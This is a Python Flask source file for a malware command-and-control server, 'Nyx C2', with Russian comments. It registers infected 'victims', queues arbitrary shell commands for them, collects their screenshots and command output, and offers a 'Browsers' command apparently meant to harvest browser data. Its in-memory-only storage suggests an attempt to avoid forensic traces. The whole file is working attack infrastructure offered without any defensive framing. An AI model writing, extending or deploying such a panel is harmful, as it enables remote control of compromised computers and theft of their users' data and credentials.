from flask import Flask, request, jsonify, render_template_string, Response
import base64, time

app = Flask(__name__)
victims = {}   # всё в памяти, не на диске
commands = {}

HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>Nyx C2</title>
    <meta charset="utf-8">
    <style>
        body { background: #111; color: #0f0; font-family: monospace; padding: 20px; }
        .victim { border: 1px solid #0f0; margin: 10px 0; padding: 10px; }
        .cmd-input { background: #000; color: #0f0; border: 1px solid #0f0; width: 70%; padding: 5px; }
        .btn { background: #0f0; color: #000; border: none; padding: 5px 10px; cursor: pointer; }
        .output { background: #000; padding: 10px; white-space: pre-wrap; max-height: 200px; overflow-y: auto; margin-top: 5px; border: 1px dashed #0f0; }
        .screen { max-width: 100%; border: 1px solid #f00; margin-top: 10px; }
    </style>
</head>
<body>
    <h1>[N]yx C2 Panel</h1>
    <div id="victims"></div>
    <script>
        function fetchVictims() {
            fetch('/api/victims').then(r => r.json()).then(data => {
                let html = '';
                for (let id in data) {
                    let v = data[id];
                    html += `<div class="victim" id="v-${id}">
                        <b>ID: ${id}</b> | Host: ${v.info.host} | User: ${v.info.user} | Last Seen: ${v.last_seen}s ago
                        <br><img class="screen" src="/screen/${id}?t=${Date.now()}" onerror="this.style.display='none'">
                        <br><input type="text" class="cmd-input" id="cmd-${id}" placeholder="enter cmd..." onkeypress="if(event.key==='Enter') sendCmd('${id}')">
                        <button class="btn" onclick="sendCmd('${id}')">Run</button>
                        <button class="btn" onclick="getBrowsers('${id}')">Browsers</button>
                        <div class="output" id="out-${id}">${v.last_output || ''}</div>
                    </div>`;
                }
                document.getElementById('victims').innerHTML = html;
            });
        }
        function sendCmd(id) {
            let cmd = document.getElementById('cmd-' + id).value;
            fetch('/api/cmd', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({id: id, cmd: cmd})});
            document.getElementById('cmd-' + id).value = '';
        }
        function getBrowsers(id) {
            fetch('/api/cmd', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({id: id, cmd: '__browsers__'})});
        }
        setInterval(fetchVictims, 3000);
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML)

@app.route('/api/checkin', methods=['POST'])
def checkin():
    data = request.json
    vid = data['id']
    if vid not in victims:
        victims[vid] = {'last_seen': time.time(), 'info': data['info'], 'last_output': ''}
        commands[vid] = []
    victims[vid]['last_seen'] = time.time()
    victims[vid]['info'] = data['info']
    if commands.get(vid):
        return jsonify({'cmd': commands[vid].pop(0)})
    return jsonify({'cmd': None})

@app.route('/api/upload_screen', methods=['POST'])
def upload_screen():
    data = request.json
    vid = data['id']
    if vid in victims:
        victims[vid]['screenshot'] = data['image']
        victims[vid]['last_seen'] = time.time()
    return jsonify({'ok': True})

@app.route('/api/upload_log', methods=['POST'])
def upload_log():
    data = request.json
    vid = data['id']
    if vid in victims:
        victims[vid]['last_output'] = data['text']
        victims[vid]['last_seen'] = time.time()
    return jsonify({'ok': True})

@app.route('/api/victims')
def get_victims():
    now = time.time()
    res = {}
    for k, v in victims.items():
        if now - v['last_seen'] < 30: # показываем онлайн (30 сек)
            res[k] = {
                'info': v['info'],
                'last_seen': int(now - v['last_seen']),
                'last_output': v.get('last_output', '')
            }
    return jsonify(res)

@app.route('/screen/<vid>')
def get_screen(vid):
    if vid in victims and 'screenshot' in victims[vid]:
        return Response(base64.b64decode(victims[vid]['screenshot']), mimetype='image/jpeg')
    return '', 404

@app.route('/api/cmd', methods=['POST'])
def queue_cmd():
    data = request.json
    vid = data['id']
    if vid in commands:
        commands[vid].append(data['cmd'])
    return jsonify({'ok': True})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)